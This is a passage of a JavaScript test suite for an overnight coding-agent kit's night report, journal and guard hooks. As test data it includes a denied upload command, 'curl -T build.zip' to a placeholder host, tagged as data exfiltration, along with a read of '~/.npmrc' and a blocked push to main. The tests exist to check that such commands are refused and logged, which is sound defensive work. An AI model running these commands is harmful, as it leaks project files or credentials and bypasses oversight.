  assert.ok(r.notes.includes("The ledger (PM/overnight/OVERNIGHT-LEDGER.md) could not be read, so the night's FLAGGED lines are not shown."), r.text);
  // a ledger and a plan outside the project: named by file name, never by an absolute path
  const out = project();
  launch(out);
  const limits = JSON.parse(fs.readFileSync(state(out, 'overnight-limits.json'), 'utf8'));
  fs.writeFileSync(state(out, 'overnight-limits.json'), JSON.stringify({ ...limits, plan: path.join(TMP, 'elsewhere', 'PLAN.md'), ledger: path.join(TMP, 'elsewhere', 'LEDGER.md') }));
  r = nightReport(out);
  assert.match(r.text, /The plan \(PLAN\.md\) could not be read/); assert.match(r.text, /The ledger \(LEDGER\.md\) does not exist/);
  assert.ok(!r.text.includes(TMP) && !r.text.includes('..'), r.text);
});

test('review 7: a journal of 200,000 lines is read without an error', () => {
  const root = project();
  const start = launch(root, { startAgo: 3600 });
  fs.mkdirSync(state(root, 'night'), { recursive: true });
  // half of them commands on one task (second review, 4: grouping them by task must not copy the list per line)
  const line = (i) => JSON.stringify(i % 2 ? { t: start + (i % 3000), k: 'reg', id: 'T-1', cmd: 'append', exit: 0, text: 'a note', last: 'OK T-1' } : { t: start + (i % 3000), k: 'guard', tool: 'Bash', what: 'x', why: 'y' });
  fs.writeFileSync(state(root, 'night', `${start}.jsonl`), Array.from({ length: 200000 }, (_, i) => line(i)).join('\n') + '\n');
  const t0 = Date.now(), r = nightReport(root), took = Date.now() - t0;
  assert.equal(r.guard.length, 100000); assert.equal(r.lastActivity, start + 2999);
  assert.match(r.text, /THE GUARD REFUSED 100000 COMMANDS\n/);
  assert.equal(r.unfinished[0].id, 'T-1');
  assert.ok(took < 8000, `the report took ${took} ms for 200,000 lines`);
});

test('review 9: a night with no stop time on record gets its own wording when it goes quiet', () => {
  const root = project();
  const start = launch(root, { startAgo: 3 * 3600 });
  fs.writeFileSync(state(root, 'overnight-limits.json'), JSON.stringify({ launchCap: 5, startEpoch: start, plan: path.join(root, 'PM', 'overnight', 'OVERNIGHT-PLAN.md') }));
  backdate(root, start, [{ t: start + 600, k: 'reg', id: 'T-1', cmd: 'status', exit: 0, text: '🔧 BUILT sha abc1234', last: 'OK T-1' }]);
  const r = nightReport(root);
  assert.match(r.text.split('\n')[0], / → no stop time · last activity \d\d:\d\d · 3 planned$/);
  assert.match(r.notes[0], /^Last activity \d\d:\d\d, 2 h 50 min ago, and this night has no stop time on record: the window may have stopped\. Look at /);
  assert.doesNotMatch(r.text, /stop time still ahead/);
});

// ---------------------------------------------------------------- second review
test('second review 2: a night that never started, with a planned task verified before it, words its note to match the sections', () => {
  const root = project(['| T-1 | one | ✅ VERIFIED verifier PASS sha abc1234 |', '| T-2 | two | ⬜ OPEN |']);
  const start = launch(root, { startAgo: 9 * 3600, stopIn: -3600, bucket: ['- T-1', '- T-2'] });
  const r = nightReport(root);
  assert.equal(r.notes[0], `Launched ${hm(start)}. Nothing was recorded after the launch: the window probably never started working. Every planned task not verified before the night is listed under never reached. Look at .claude/.state/overnight-${ymd(start)}.log.`);
  assert.deepEqual([r.already.map((x) => x.id), r.never.map((x) => x.id)], [['T-1'], ['T-2']]);
  assert.match(r.brief[1], /not verified before the night is listed under never reached/);
});

test('second review 3: a window that dies on a task outside the plan still gets the "probably stopped" warning; a parked task does not ask for one', () => {
  // every planned task is closed, then the window dies at work on T-5, hours before the stop time
  const rows = ['| T-1 | one | ✅ VERIFIED verifier PASS sha abc1234 |', '| T-5 | five | 🔧 BUILT sha def5678 |'];
  const root = project(rows);
  const start = launch(root, { startAgo: 9 * 3600, stopIn: -3600, bucket: ['- T-1'] });
  const closed = { t: start + 600, k: 'reg', id: 'T-1', cmd: 'status', exit: 0, text: '✅ VERIFIED verifier PASS', last: 'OK T-1' };
  backdate(root, start, [closed, { t: start + 3.5 * 3600, k: 'reg', id: 'T-5', cmd: 'status', exit: 0, text: '🔧 BUILT sha def5678', last: 'OK T-5' }]);
  let r = nightReport(root);
  assert.deepEqual(r.unfinished.map((x) => x.id), ['T-5']);
  assert.match(r.notes[0], /^Last activity \d\d:\d\d, 4 h 30 min before the stop time: the window probably stopped\. Look at /);
  // decided: a task the night parked is dealt with (it waits for the user, not for the window), so a night that
  // closed or parked everything planned and then went quiet is not called stopped
  const parked = project(['| T-1 | one | ✅ VERIFIED verifier PASS sha abc1234 |', '| T-2 | two | ⏸ PARKED needs the logo |']);
  const s2 = launch(parked, { startAgo: 9 * 3600, stopIn: -3600, bucket: ['- T-1', '- T-2'] });
  backdate(parked, s2, [{ ...closed, t: s2 + 600 }, { t: s2 + 900, k: 'reg', id: 'T-2', cmd: 'status', exit: 0, text: '⏸ PARKED needs the logo', last: 'OK T-2' }]);
  r = nightReport(parked);
  assert.deepEqual([r.done.length, r.parked.length, r.notes], [1, 1, []]);
});

test('second review 5: a report saved before the night is settled is provisional, and the first settled save replaces it, once', () => {
  const root = project();
  const start = launch(root, { startAgo: 3600, stopIn: -60 });
  fs.writeFileSync(state(root, 'overnight.lock'), 'pid=1\n'); // the window is open, writing its handover at the stop time
  reg(root, ['status', 'T-1', '🔧 BUILT sha abc1234'], { night: true });
  const first = reg(root, ['night', '--write'], { night: true });
  const rel = `.claude/reports/NIGHT-${ymd(start)}.md`, file = path.join(root, rel);
  assert.match(first.out, new RegExp(`\\nsaved ${rel.replace(/\./g, '\\.')} \\(provisional: the night is still running; a save after it is settled replaces it\\)\\nOK night`));
  assert.match(fs.readFileSync(file, 'utf8'), /^Provisional: saved while the night was still running\. The first save after the night is settled replaces this file\.\n\n# Night report /);
  assert.doesNotMatch(fs.readFileSync(file, 'utf8'), /T-2 {2}not finished/);
  // session start does not save while the night is unsettled, and leaves the provisional file as it is
  assert.equal(nightReport(root, { save: 'over' }).saved, null);
  // the window closes one more task, then ends; the next save is the settled one and replaces the provisional file
  reg(root, ['status', 'T-2', '🔧 BUILT sha def5678'], { night: true });
  fs.rmSync(state(root, 'overnight.lock'));
  const settled = nightReport(root, { save: 'over' });
  assert.deepEqual(settled.saved, { path: rel, wrote: true, provisional: false, replaced: true });
  const body = fs.readFileSync(file, 'utf8');
  assert.match(body, /^# Night report /); assert.match(body, /T-2 {2}not finished: built at def5678, not checked/);
  assert.deepEqual(fs.readdirSync(path.dirname(file)), [path.basename(file)], 'one file, no temp copy left');
  // a settled report is never overwritten
  reg(root, ['status', 'T-3', '🔧 BUILT sha 1234567'], { night: true });
  assert.deepEqual(nightReport(root, { save: true }).saved, { path: rel, wrote: false, provisional: false });
  assert.match(reg(root, ['night', '--write']).out, /\nalready saved: .*\(a settled report is never overwritten\)\n/);
  assert.equal(fs.readFileSync(file, 'utf8'), body);
});

// ---------------------------------------------------------------- third review
test('third review 1: paths in a journal line, one rule, by table', () => {
  // A stand-in project whose real path differs from the spelling the journal is given (as /private/tmp/p and /tmp/p).
  const made = project();
  const start = launch(made);
  const R = path.join(TMP, 'deep', 'proj'), L = path.join(TMP, 'lnk-proj'), H = os.homedir();
  fs.mkdirSync(path.dirname(R), { recursive: true }); fs.renameSync(made, R); fs.symlinkSync(R, L);
  const table = [
    // shortened: the project
    [`cat ${R}/a.js`, 'cat a.js'], [`cat ${L}/src/a.js ${R}/b/c.js`, 'cat src/a.js b/c.js'], [`ls ${R}/.git`, 'ls .git'],
    [`ls ${R}`, 'ls <project>'], [`ls "${R}/"`, 'ls "<project>/"'], [`cd ${R}/;ls`, 'cd <project>/;ls'], [`cd ${L}/ && ls`, 'cd <project>/ && ls'],
    [`an edit outside ${R}.`, 'an edit outside <project>.'], [`refused: "${R}." is`, 'refused: "<project>." is'], [`(${R})`, '(<project>)'],
    // shortened: after any sign that is not part of a path name
    [`curl -d @${R}/x.json`, 'curl -d @x.json'], [`cc -I${R}/inc -o${R}/out`, 'cc -Iinc -oout'], [`node file://${R}/x.mjs`, 'node file://x.mjs'],
    [`X=${R}/a --out=${R}/b a:${R}/c !${R}/d *${R}/e +${R}/f`, 'X=a --out=b a:c !d *e +f'], [`'${R}/q' \`${R}/r\``, "'q' `r`"],
    // shortened: the home folder, its slash kept
    [`cat ${H}/.npmrc`, 'cat ~/.npmrc'], [`ls ${H}`, 'ls ~'], [`@${H}/x.json -I${H}/inc file://${H}/y`, '@~/x.json -I~/inc file://~/y'], [`See ${H}.`, 'See ~.'], [`cd ${H}/;ls`, 'cd ~/;ls'],
    // left whole: a sibling folder, and the same path inside another path
    [`ls ${R}-backup/a.txt`, null], [`ls ${R}.old`, null], [`ls ${R}.git/config`, null], [`ls ${R}2/x`, null], [`ls ${R}_x`, null], [`ls ${H}-old/x ${H}.bak`, null],
    [`cat /backup${R}/x.js`, null], [`cat /Volumes/Disk${H}/notes.txt`, null], [`cat x${L}/a`, null], [`cat ~${H}/b`, null], [`cat .${R}/c`, null], [`cat -${R}/d`, null], [`cat --I${R}/d`, null],
  ];
  for (const [what, want] of table) {
    assert.equal(nightJournal(L, { k: 'guard', tool: 'Bash', what, why: `${what} is refused` }), true, what);
    const l = journalOf(R, start).at(-1);
    assert.equal(l.what, want ?? what, what); assert.equal(l.why, `${want ?? what} is refused`, what);
  }
  // every example of the review's message, with stand-in folders
  const P = fs.realpathSync(fs.mkdtempSync(path.join(TMP, 'm-')));
  const fake = path.join(P, 'proj'); fs.mkdirSync(path.join(fake, '.claude', '.state'), { recursive: true });
  fs.writeFileSync(path.join(fake, '.claude', '.state', 'overnight-limits.json'), JSON.stringify({ launchCap: 1, stopEpoch: now() + 600, startEpoch: now() - 5 }));
  const say = (what) => { nightJournal(fake, { k: 'guard', tool: 'Bash', what }); return fs.readFileSync(path.join(fake, '.claude', '.state', 'night', fs.readdirSync(path.join(fake, '.claude', '.state', 'night'))[0]), 'utf8').trim().split('\n').map((x) => JSON.parse(x)).at(-1).what; };
  assert.equal(say(`@${fake}/x.json -I${fake}/inc -o${fake}/out file://${fake}/x.mjs !${fake}/a *${fake}/b +${fake}/c`), '@x.json -Iinc -oout file://x.mjs !a *b +c');
  assert.equal(say(`cd ${fake}/;ls`), 'cd <project>/;ls'); assert.equal(say(`outside ${fake}.`), 'outside <project>.');
  assert.equal(say(`cat ${fake}/b/a.js /backup${fake}/b/x.js`), `cat b/a.js /backup${fake}/b/x.js`);
  assert.equal(say(`ls ${fake}-backup`), `ls ${fake}-backup`);
});

test('third review 3: a note on a row outside the plan, or a minted row with a note, is not unfinished work and raises no "stopped" warning', () => {
  const root = project(['| T-1 | one | ✅ VERIFIED verifier PASS sha abc1234 |', '| T-4 | four | ⬜ OPEN |', '| T-5 | five | ✅ VERIFIED verifier PASS sha 1111111 |', '| T-6 | six | ⬜ OPEN |', '| T-9 | found on the way | ⬜ OPEN |']);
  const start = launch(root, { startAgo: 9 * 3600, stopIn: -3600, bucket: ['- T-1'] });
  const at = start + 900, line = (id, cmd, text, exit = 0) => ({ t: at, k: 'reg', id, cmd, exit, text, last: exit ? 'ERR refused' : `OK ${id}` });
  backdate(root, start, [line('T-1', 'status', '✅ VERIFIED verifier PASS'), line('T-4', 'append', 'seen: the footer is off too'), line('T-5', 'append', 'a note'), line('T-9', 'mint'), line('T-9', 'append', 'see T-1')]);
  let r = nightReport(root);
  assert.deepEqual([r.done.map((x) => x.id), r.unfinished, r.already, r.minted, r.touched], [['T-1'], [], [], [{ id: 'T-9', line: '' }], [{ id: 'T-4', line: 'row is OPEN' }, { id: 'T-5', line: 'row is VERIFIED' }]]);
  assert.deepEqual(r.notes, [], 'everything planned is done and nothing is unfinished: no warning');
  assert.match(r.text, /TASK ROWS THE NIGHT ADDED \(1\)\n {2}T-9\nROWS OUTSIDE THE PLAN THE NIGHT ONLY ADDED A NOTE TO \(2\)\n {2}T-4 {2}row is OPEN\n {2}T-5 {2}row is VERIFIED\n/);
  assert.doesNotMatch(r.text, /FAILED OR NOT FINISHED/);
  // a row outside the plan whose STATUS the night moved, and that is not closed, is unfinished, and warns
  fs.appendFileSync(state(root, 'night', `${start}.jsonl`), JSON.stringify(line('T-4', 'status', '🔧 BUILT sha abc1234')) + '\n');
  fs.writeFileSync(path.join(root, '.claude', 'TASKS.md'), fs.readFileSync(path.join(root, '.claude', 'TASKS.md'), 'utf8').replace('| T-4 | four | ⬜ OPEN |', '| T-4 | four | 🔧 BUILT sha abc1234 |'));
  r = nightReport(root);
  assert.deepEqual(r.unfinished, [{ id: 'T-4', line: "not finished: built at abc1234, not checked · not in the plan's Bucket 1" }]);
  assert.match(r.notes[0], /the window probably stopped/);
});

// a night whose window is open at the stop time, with a provisional report already saved
function provisional() {
  const root = project();
  const start = launch(root, { startAgo: 3600, stopIn: -60 });
  fs.writeFileSync(state(root, 'overnight.lock'), 'pid=1\n');
  assert.equal(nightReport(root, { save: true }).saved.provisional, true);
  const file = path.join(root, '.claude', 'reports', `NIGHT-${ymd(start)}.md`);
  return { root, start, file, dir: path.dirname(file), body: fs.readFileSync(file, 'utf8') };
}

test('third review 4: a replace that fails leaves no temp file behind, and says why', () => {
  const { root, file, dir, body } = provisional();
  fs.rmSync(state(root, 'overnight.lock'));
  const rename = fs.renameSync;
  fs.renameSync = () => { throw Object.assign(new Error('EBUSY: the file is held'), { code: 'EBUSY' }); };
  let r; try { r = nightReport(root, { save: true }); } finally { fs.renameSync = rename; }
  assert.equal(r.saved, null); assert.match(r.saveError, /EBUSY/);
  assert.deepEqual(fs.readdirSync(dir), [path.basename(file)], 'no NIGHT-*.md.tmp-<pid> left');
  assert.equal(fs.readFileSync(file, 'utf8'), body, 'the provisional file is as it was');
  assert.equal(nightReport(root, { save: true }).saved.replaced, true, 'and the next save goes through');
});

test('third review 5: a settled report saved by another session in between is not overwritten', () => {
  const { root, file, dir } = provisional();
  // this session is still unsettled (it would write a provisional copy); while its temp copy is being written,
  // another session saves the settled report
  const settled = '# Night report\n\nLaunch: ' + JSON.parse(fs.readFileSync(state(root, 'overnight-limits.json'), 'utf8')).startEpoch + ' · the settled one\n';
  const write = fs.writeFileSync;
  fs.writeFileSync = (f, ...rest) => { write(f, ...rest); if (String(f).includes('.tmp-')) write(file, settled); };
  let r; try { r = nightReport(root, { save: true }); } finally { fs.writeFileSync = write; }
  assert.deepEqual(r.saved, { path: path.relative(root, file), wrote: false, provisional: false });
  assert.equal(fs.readFileSync(file, 'utf8'), settled);
  assert.deepEqual(fs.readdirSync(dir), [path.basename(file)]);
});

test('third review 6: a report file that is not on this disk stops the save; no second file under another name', () => {
  const { root, file, dir, body } = provisional();
  fs.rmSync(state(root, 'overnight.lock'));
  const had = process.env.CLOCKWORK_FAKE_OFFLOADED;
  process.env.CLOCKWORK_FAKE_OFFLOADED = file;
  let r; try { r = nightReport(root, { save: true }); } finally { if (had === undefined) delete process.env.CLOCKWORK_FAKE_OFFLOADED; else process.env.CLOCKWORK_FAKE_OFFLOADED = had; }
  assert.equal(r.saved, null);
  assert.match(r.saveError, /^\.claude\/reports\/NIGHT-\d{4}-\d\d-\d\d\.md exists but is .*: make it available on this disk first, then run registry\.mjs night --write$/);
  assert.deepEqual(fs.readdirSync(dir), [path.basename(file)]); assert.equal(fs.readFileSync(file, 'utf8'), body);
  const cli = reg(root, ['night', '--write'], { env: { CLOCKWORK_FAKE_OFFLOADED: file } });
  assert.equal(cli.code, 0); assert.match(cli.out, /\nWARN: the report was not saved \(\.claude\/reports\/NIGHT-.* make it available on this disk first/);
});

test('third review 7: a night that never started, with every planned task verified before it, does not point at a never-reached list', () => {
  const root = project(['| T-1 | one | ✅ VERIFIED verifier PASS sha abc1234 |', '| T-2 | two | ✅ VERIFIED verifier PASS sha def5678 |']);
  const start = launch(root, { startAgo: 9 * 3600, stopIn: -3600, bucket: ['- T-1', '- T-2'] });
  const r = nightReport(root);
  assert.equal(r.notes[0], `Launched ${hm(start)}. Nothing was recorded after the launch: the window probably never started working. Every planned task was verified before the night. Look at .claude/.state/overnight-${ymd(start)}.log.`);
  assert.deepEqual([r.never, r.already.length], [[], 2]); assert.doesNotMatch(r.text, /never reached/i);
});

test('third review 2: the docs say which saved report is replaced and which never is', () => {
  const kit = path.resolve(KIT, '..', '..', '..');
  const said = /settled report is never (replaced|overwritten)/i;
  for (const f of ['CHANGELOG.md', 'src/registry/cli.mjs', 'src/registry/night.mjs', 'plugin/templates/claude/hooks/session-start.mjs']) {
    const text = fs.readFileSync(path.join(kit, f), 'utf8');
    assert.match(text, said, f); assert.match(text, /provisional/i, f);
    assert.doesNotMatch(text, /saved report is never (replaced|overwritten)|\(never overwritten\)|NIGHT-<date>\.md`, never overwritten/, f);
  }
});

// ---------------------------------------------------------------- fourth review
test('fourth review 1: a refused command, a tried status, a compact or a dedupe is never "only a note"; a minted row that was then refused is not "added"', () => {
  const root = project(['| T-1 | one | ✅ VERIFIED verifier PASS sha abc1234 |', '| T-2 | two | ⬜ OPEN |', '| T-3 | three | ⬜ OPEN |', '| T-4 | four | ⬜ OPEN |', '| T-5 | five | ⬜ OPEN |', '| T-6 | six | ⬜ OPEN |', '| T-7 | seven | ⬜ OPEN |', '| T-9 | minted | ⬜ OPEN |']);
  const start = launch(root, { startAgo: 9 * 3600, stopIn: -3600, bucket: ['- T-1', '- T-9'] });
  const line = (id, cmd, exit = 0, text = '') => ({ t: start + 900, k: 'reg', id, cmd, exit, text, last: exit ? 'ERR refused' : `OK ${id}` });
  backdate(root, start, [line('T-1', 'status', 0, '✅ VERIFIED verifier PASS'),
    line('T-2', 'status', 1, '✅ VERIFIED no report'), line('T-3', 'append', 1, 'too long'), line('T-4', 'append', 0, 'a note'), line('T-4', 'compact'), line('T-5', 'dedupe'), line('T-6', 'append', 0, 'a note'), line('T-6', 'status', 3, '✅ VERIFIED x'),
    line('T-7', 'append', 0, 'a note'), line('T-9', 'mint'), line('T-9', 'status', 1, '✅ VERIFIED no report')]);
  const r = nightReport(root);
  assert.deepEqual(r.touched.map((x) => x.id), ['T-7'], 'only the row whose every write was an accepted note');
  assert.deepEqual(r.minted, []);
  assert.deepEqual(r.unfinished.map((x) => x.id), ['T-9', 'T-2', 'T-3', 'T-4', 'T-5', 'T-6']);
  assert.match(r.unfinished[0].line, /^not finished: row is OPEN · last: status "✅ VERIFIED no report" · its last command was refused \(exit 1\): ERR refused$/);
  assert.match(r.unfinished[1].line, /its last command was refused \(exit 1\): ERR refused · not in the plan's Bucket 1$/);
  assert.match(r.unfinished[5].line, /refused \(exit 3\)/);
  assert.match(r.notes[0], /the window probably stopped/);
});

test('fourth review 2: sessions saving at the same moment make one report file, never a second name for the same night', async () => {
  const root = project();
  const start = launch(root, { startAgo: 9 * 3600, stopIn: -3600 });
  const code = `const R = await import(${JSON.stringify(pathToFileURL(TOOL).href)}); const r = R.nightReport(process.argv[1], { save: true }); console.log(JSON.stringify(r.saved || { error: r.saveError }));`;
  const outs = await Promise.all(Array.from({ length: 16 }, () => new Promise((done) => { let out = ''; const c = spawn(process.execPath, ['--input-type=module', '-e', code, root], { env: ENV }); c.stdout.on('data', (d) => { out += d; }); c.on('close', () => done(JSON.parse(out))); })));
  const dir = path.join(root, '.claude', 'reports');
  assert.deepEqual(fs.readdirSync(dir), [`NIGHT-${ymd(start)}.md`], 'one file, no second name, no temp copy');
  assert.equal(outs.filter((o) => o.wrote).length, 1, JSON.stringify(outs)); assert.ok(outs.every((o) => o.path === `.claude/reports/NIGHT-${ymd(start)}.md`));
  // the file is never seen half-written: it is linked into place whole
  const two = project(); const s2 = launch(two, { startAgo: 9 * 3600, stopIn: -3600 });
  const link = fs.linkSync; let seen = null;
  fs.linkSync = (from, to) => { seen = { there: fs.existsSync(to), whole: /^# Night report [^]*```\n$/.test(fs.readFileSync(from, 'utf8')) }; return link(from, to); };
  try { assert.equal(nightReport(two, { save: true }).saved.wrote, true); } finally { fs.linkSync = link; }
  assert.deepEqual(seen, { there: false, whole: true });
  // a disk without hard links: the file is still created, and still never overwritten
  fs.rmSync(path.join(two, '.claude', 'reports', `NIGHT-${ymd(s2)}.md`));
  fs.linkSync = () => { throw Object.assign(new Error('EPERM'), { code: 'EPERM' }); };
  try { assert.equal(nightReport(two, { save: true }).saved.wrote, true); assert.equal(nightReport(two, { save: true }).saved.wrote, false); } finally { fs.linkSync = link; }
  assert.deepEqual(fs.readdirSync(path.join(two, '.claude', 'reports')), [`NIGHT-${ymd(s2)}.md`]);
});

test('fourth review 3: a taken name that has gone is written again; one that cannot be read is said so, not called offloaded', () => {
  const root = project();
  const start = launch(root, { startAgo: 9 * 3600, stopIn: -3600 });
  const rel = `.claude/reports/NIGHT-${ymd(start)}.md`, link = fs.linkSync;
  let calls = 0; // the first try finds the name taken, and by the time it is looked at the file is gone
  fs.linkSync = (from, to) => { if (++calls === 1) throw Object.assign(new Error('EEXIST'), { code: 'EEXIST' }); return link(from, to); };
  let r; try { r = nightReport(root, { save: true }); } finally { fs.linkSync = link; }
  assert.deepEqual([calls, r.saved], [2, { path: rel, wrote: true, provisional: false }]);
  // there, but not a file that can be read
  fs.rmSync(path.join(root, rel)); fs.mkdirSync(path.join(root, rel));
  r = nightReport(root, { save: true });
  assert.equal(r.saved, null);
  assert.equal(r.saveError, `${rel} exists but cannot be read, so it is not known whether it is this night's report: look at the file, then run registry.mjs night --write`);
  assert.doesNotMatch(r.saveError, /iCloud|not stored on this disk/);
  assert.deepEqual(fs.readdirSync(path.join(root, '.claude', 'reports')), [path.basename(rel)]);
});

test('fourth review 4: PRIVACY.md names the night report by the registry folder, with its default', () => {
  const text = fs.readFileSync(path.resolve(KIT, '..', '..', '..', 'PRIVACY.md'), 'utf8');
  assert.ok(text.includes('`<registryDir>/reports/NIGHT-<date>.md` (default `.claude/reports/`)'));
});

// ---------------------------------------------------------------- the hooks that write
test('guard-bash overnight: a refusal is journalled, every call sets the marks, and the answer is the same with or without a night', () => {
  const plain = project(), root = project();
  const start = launch(root);
  for (const input of [{ tool_name: 'Bash', tool_input: { command: 'git push origin main' } }, { tool_name: 'Bash', tool_input: { command: 'ls' } }, { tool_name: 'Agent', tool_input: { description: 'a builder', prompt: 'x', subagent_type: 'builder' } }]) {
    const a = hook('guard-bash.mjs', plain, input), b = hook('guard-bash.mjs', root, input);
    if (input.tool_name !== 'Agent') { assert.equal(b.stdout.split(root).join(plain), a.stdout); assert.equal(b.stderr.split(root).join(plain), a.stderr); assert.equal(b.status, a.status); }
  }
  const lines = journalOf(root, start);
  assert.deepEqual(lines.map((l) => [l.k, l.tool, l.what]), [['guard', 'Bash', 'git push origin main']]);
  assert.match(lines[0].why, /^Blocked during an overnight run: "git push origin main" changes production or main/);
  assert.ok(fs.existsSync(state(root, 'night', 'tick')));
  // past the launch cap: the launch hook's refusal is journalled too
  fs.writeFileSync(state(root, 'overnight-launches'), '5\n');
  assert.equal(hook('guard-bash.mjs', root, { tool_name: 'Agent', tool_input: { description: 'one more', prompt: 'x', subagent_type: 'builder' } }).status, 2);
  assert.deepEqual(journalOf(root, start).slice(1).map((l) => [l.k, l.tool, l.what]), [['guard', 'Agent', 'builder: one more']]);
  // by day: nothing written
  hook('guard-bash.mjs', root, { tool_name: 'Bash', tool_input: { command: 'git add -A' } }, { night: false });
  assert.equal(journalOf(root, start).length, 2);
});

test('guard-edit overnight: a refused edit is journalled with its path; the answer is the same with or without a night', () => {
  const plain = project(), root = project();
  const start = launch(root);
  for (const [dir] of [[plain], [root]]) fs.writeFileSync(path.join(dir, 'notes.md'), 'x\n');
  const input = (dir, f) => ({ tool_name: 'Edit', tool_input: { file_path: path.join(dir, f), old_string: 'a', new_string: 'b' } });
  for (const f of ['.claude/clockwork.json', 'notes.md', '.claude/TASKS.md']) {
    const a = hook('guard-edit.mjs', plain, input(plain, f)), b = hook('guard-edit.mjs', root, input(root, f));
    assert.equal(b.stdout.split(root).join(plain), a.stdout, f); assert.equal(b.stderr.split(root).join(plain), a.stderr, f); assert.equal(b.status, a.status, f);
  }
  const lines = journalOf(root, start);
  assert.deepEqual(lines.map((l) => [l.k, l.tool, l.what]), [['guard', 'Edit', '.claude/clockwork.json'], ['guard', 'Edit', '.claude/TASKS.md']]);
  assert.match(lines[0].why, /is one of Clockwork's own guard files/);
  assert.match(lines[1].why, /TASKS\.md is a registry file/);
  assert.ok(fs.existsSync(state(root, 'night', 'tick')));
});

test('a journal that cannot be written never changes a guard\'s answer or a command\'s result', () => {
  const plain = project(), root = project();
  launch(root);
  fs.writeFileSync(state(root, 'night'), 'a file where the folder should be\n');
  const push = { tool_name: 'Bash', tool_input: { command: 'git push origin main' } };
  const a = hook('guard-bash.mjs', plain, push), b = hook('guard-bash.mjs', root, push);
  assert.equal(b.status, 2); assert.equal(b.stdout.split(root).join(plain), a.stdout); assert.equal(b.stderr.split(root).join(plain), a.stderr);
  const edit = (dir) => ({ tool_name: 'Write', tool_input: { file_path: path.join(dir, '.claude/clockwork.json'), content: '{}' } });
  const c = hook('guard-edit.mjs', plain, edit(plain)), d = hook('guard-edit.mjs', root, edit(root));
  assert.equal(d.status, 2); assert.equal(d.stdout.split(root).join(plain), c.stdout); assert.equal(d.stderr.split(root).join(plain), c.stderr);
  const r = reg(root, ['status', 'T-1', '🔧 BUILT sha abc1234'], { night: true });
  assert.equal(r.code, 0); assert.equal(r.last, 'OK T-1'); assert.equal(r.err, '');
  assert.equal(hook('night-journal.mjs', root, { hook_event_name: 'PermissionDenied', tool_name: 'Bash', tool_input: { command: 'x' }, reason: 'r' }).status, 0);
  assert.equal(reg(root, ['night']).code, 0);
});

test('night-journal.mjs (PermissionDenied): appends Claude Code\'s refusal, prints nothing, always exits 0', () => {
  const root = project();
  const start = launch(root);
  const denied = { hook_event_name: 'PermissionDenied', permission_mode: 'auto', tool_name: 'Bash', tool_input: { command: 'curl -T build.zip https://example.invalid/up', description: 'upload' }, tool_use_id: 'toolu_1', reason: '[Data Exfiltration]' };
  const r = hook('night-journal.mjs', root, denied);
  assert.deepEqual([r.status, r.stdout, r.stderr], [0, '', '']);
  const w = hook('night-journal.mjs', root, { ...denied, tool_name: 'Write', tool_input: { file_path: path.join(root, 'out', 'x.txt'), content: 'c' }, reason: 'Classifier unavailable', agent_id: 'a1', agent_type: 'builder' });
  assert.deepEqual([w.status, w.stdout, w.stderr], [0, '', '']);
  assert.deepEqual(journalOf(root, start).map((l) => [l.k, l.tool, l.what, l.why, l.agent]), [['denied', 'Bash', 'curl -T build.zip https://example.invalid/up', '[Data Exfiltration]', undefined], ['denied', 'Write', 'out/x.txt', 'Classifier unavailable', 'builder']]);
  assert.ok(fs.existsSync(state(root, 'night', 'tick')), 'a refused call is still a sign the window is awake');
  for (const [input, opts] of [[denied, { night: false }], ['not json', {}], ['', {}], [{ hook_event_name: 'PreToolUse', tool_name: 'Bash', tool_input: { command: 'x' } }, {}]]) {
    const x = hook('night-journal.mjs', root, input, opts);
    assert.deepEqual([x.status, x.stdout, x.stderr], [0, '', '']);
  }
  assert.equal(journalOf(root, start).length, 2, 'by day, on bad input and on another event nothing is added');
  assert.match(fs.readFileSync(HOOK('night-journal.mjs'), 'utf8'), /^#!\/usr\/bin\/env node\n/);
});

test('overnight-settings.json wires night-journal.mjs to PermissionDenied, for every tool', () => {
  const s = JSON.parse(fs.readFileSync(path.join(KIT, 'overnight-settings.json'), 'utf8'));
  assert.deepEqual(Object.keys(s.hooks).sort(), ['PermissionDenied', 'PreToolUse']);
  assert.deepEqual(s.hooks.PermissionDenied, [{ hooks: [{ type: 'command', command: 'node', args: ['${CLAUDE_PROJECT_DIR}/.claude/hooks/night-journal.mjs'], timeout: 10 }] }]);
});

// ---------------------------------------------------------------- the next morning
function sessionStart(root, env = {}) {
  const r = spawnSync(process.execPath, [HOOK('session-start.mjs')], { cwd: root, input: JSON.stringify({ session_id: 'morning', cwd: root, hook_event_name: 'SessionStart', source: 'startup' }), encoding: 'utf8', env: { ...ENV, CLAUDE_PROJECT_DIR: root, PATH: process.env.PATH, ...env } });
  assert.equal(r.status, 0, r.stderr);
  return JSON.parse(r.stdout).hookSpecificOutput.additionalContext;
}

test('session start by day: the last night\'s count line, its PARKED lines and where the full report is; the report is saved', () => {
  const root = project(['| T-1 | one | ⬜ OPEN |', '| T-2 | two | ⬜ OPEN |', '| T-3 | three | ⬜ OPEN |']);
  const start = launch(root, { startAgo: 9 * 3600, stopIn: -3600 });
  fs.writeFileSync(path.join(root, '.claude', 'TASKS.md'), fs.readFileSync(path.join(root, '.claude', 'TASKS.md'), 'utf8').replace('| T-1 | one | ⬜ OPEN |', '| T-1 | one | ⏸ PARKED Failed 2 checks. Reopen, or void it? |').replace('| T-2 | two | ⬜ OPEN |', '| T-2 | two | 🔧 BUILT sha abc1234 |'));
  backdate(root, start, [{ t: start + 600, k: 'reg', id: 'T-1', cmd: 'status', exit: 0, text: '⏸ PARKED Failed 2 checks. Reopen, or void it?', last: 'OK T-1' }, { t: start + 7 * 3600 + 3000, k: 'reg', id: 'T-2', cmd: 'status', exit: 0, text: '🔧 BUILT sha abc1234', last: 'OK T-2' }]);
  const ctx = sessionStart(root);
  const saved = `.claude/reports/NIGHT-${ymd(start)}.md`;
  assert.ok(ctx.includes(`The last night (launched ${ymd(start)} ${hm(start)}, stop time ${hm(start + 8 * 3600)}): 0 done · 1 parked (T-1) · 1 failed or not finished (T-2) · 1 never reached (T-3) · 0 flagged by the night · the guard refused 0, Claude Code 0.\nPARKED T-1: Failed 2 checks. Reopen, or void it?\nFull report: node .claude/tools/registry.mjs night (saved: ${saved})`), ctx);
  assert.match(fs.readFileSync(path.join(root, saved), 'utf8'), /PARKED — needs your answer \(1\)\n {2}T-1 {2}Failed 2 checks/);
  // the night's own window (OVERNIGHT=1) gets no such lines
  assert.doesNotMatch(sessionStart(root, { OVERNIGHT: '1' }), /The last night|A night is running/);
});

test('session start: a night older than 36 hours is shown only while a task it parked is still parked', () => {
  const root = project(['| T-1 | one | ⏸ PARKED needs the logo |', '| T-2 | two | ⬜ OPEN |']);
